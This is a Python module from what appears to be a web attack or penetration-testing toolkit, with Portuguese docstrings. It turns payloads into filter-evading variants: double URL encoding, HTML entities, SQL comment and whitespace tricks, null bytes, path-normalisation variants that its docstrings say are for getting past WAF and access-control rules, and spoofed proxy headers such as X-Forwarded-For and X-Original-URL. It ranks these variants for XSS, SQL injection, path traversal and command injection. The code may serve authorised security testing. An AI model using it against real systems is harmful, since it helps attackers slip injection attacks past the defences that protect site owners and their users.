"""Evasão de mecanismos de segurança: codificações, variantes de caminho e cabeçalhos."""
from __future__ import annotations

import html
import urllib.parse

from .payloads import url_encode


def case_swap(payload: str) -> str:
    return "".join(ch.upper() if i % 2 else ch.lower() for i, ch in enumerate(payload))


def html_entities(payload: str) -> str:
    return "".join(f"&#x{ord(ch):x};" if ch in "<>\"'&" else ch for ch in payload)


def unicode_escape(payload: str) -> str:
    return "".join(f"\\u{ord(ch):04x}" if ch in "<>\"'&" else ch for ch in payload)


def sql_comment(payload: str) -> str:
    """Insere comentários inline em palavras-chave SQL (bom para xss? não: uso SQL)."""
    out = []
    for i, ch in enumerate(payload):
        out.append(ch)
        if ch.isalpha() and i + 1 < len(payload) and payload[i + 1].isalpha() and (i % 3 == 1):
            out.append("/**/")
    return "".join(out)


def sql_whitespace(payload: str) -> str:
    return payload.replace(" ", "/**/\t")


def null_byte(payload: str) -> str:
    return payload + "%00"


def slashes(payload: str) -> str:
    return payload.replace("/", "\\/")


ENCODERS = {
    "url": lambda p: url_encode(p),
    "url-double": lambda p: url_encode(p, double=True),
    "html-entities": html_entities,
    "unicode": unicode_escape,
    "case": case_swap,
    "sql-comment": sql_comment,
    "sql-whitespace": sql_whitespace,
    "null-byte": null_byte,
    "slashes": slashes,
    "html-escape": html.escape,
}


def variants(payload: str) -> dict[str, str]:
    """Todas as variantes de codificação para um payload."""
    out = {"original": payload}
    for name, fn in ENCODERS.items():
        try:
            value = fn(payload)
        except Exception:
            continue
        if value != payload:
            out[name] = value
    return out


def path_variants(path: str) -> list[str]:
    """Variantes de normalização de caminho para contornar regras simples de WAF/ACL."""
    stripped = path.lstrip("/")
    candidates = [
        "/" + stripped,
        "//" + stripped,
        "/./" + stripped,
        "/%2e/" + stripped,
        "/%2e%2e/../" + stripped,
        "/" + stripped + "%2f",
        "/" + stripped + "%00",
        "/" + stripped.replace("/", "%2f"),
        "/" + stripped.upper(),
    ]
    if "/" in stripped:
        parent, leaf = stripped.rsplit("/", 1)
        candidates.append(f"/{parent}/./{leaf}")
        candidates.append(f"/{parent}/%2e%2e/{parent}/{leaf}")
    out: list[str] = []
    for value in candidates:
        if value not in out:
            out.append(value)
    return out


def header_sets(client_ip: str = "127.0.0.1") -> list[dict[str, str]]:
    """Cabeçalhos de confiança/proxy frequentemente usados para bypass de ACL."""
    return [
        {"X-Forwarded-For": client_ip},
        {"X-Forwarded-Host": "evil.invalid"},
        {"X-Forwarded-For": client_ip, "X-Real-IP": client_ip},
        {"X-Original-URL": "/"},
        {"X-Rewrite-URL": "/"},
        {"X-Custom-IP-Authorization": client_ip},
        {"X-Forwarded-Prefix": "/"},
        {"X-HTTP-Method-Override": "GET"},
    ]


def evasion_matrix(payload: str) -> dict[str, object]:
    return {"payload": payload, "encodings": variants(payload)}


def payload_variants_for(klass: str, payload: str) -> list[str]:
    """Variantes úteis por classe, em ordem de menor para maior distorção."""
    base = variants(payload)
    order = {
        "xss": ["original", "url", "url-double", "html-entities", "unicode", "case"],
        "sqli": ["original", "url", "url-double", "sql-comment", "sql-whitespace", "case"],
        "path_traversal": ["original", "url", "url-double", "slashes", "null-byte"],
        "command": ["original", "url", "url-double", "case", "null-byte"],
    }.get(klass, ["original", "url", "url-double", "case"])
    seen, out = set(), []
    for name in order:
        value = base.get(name)
        if value and value not in seen:
            seen.add(value)
            out.append(value)
    return out
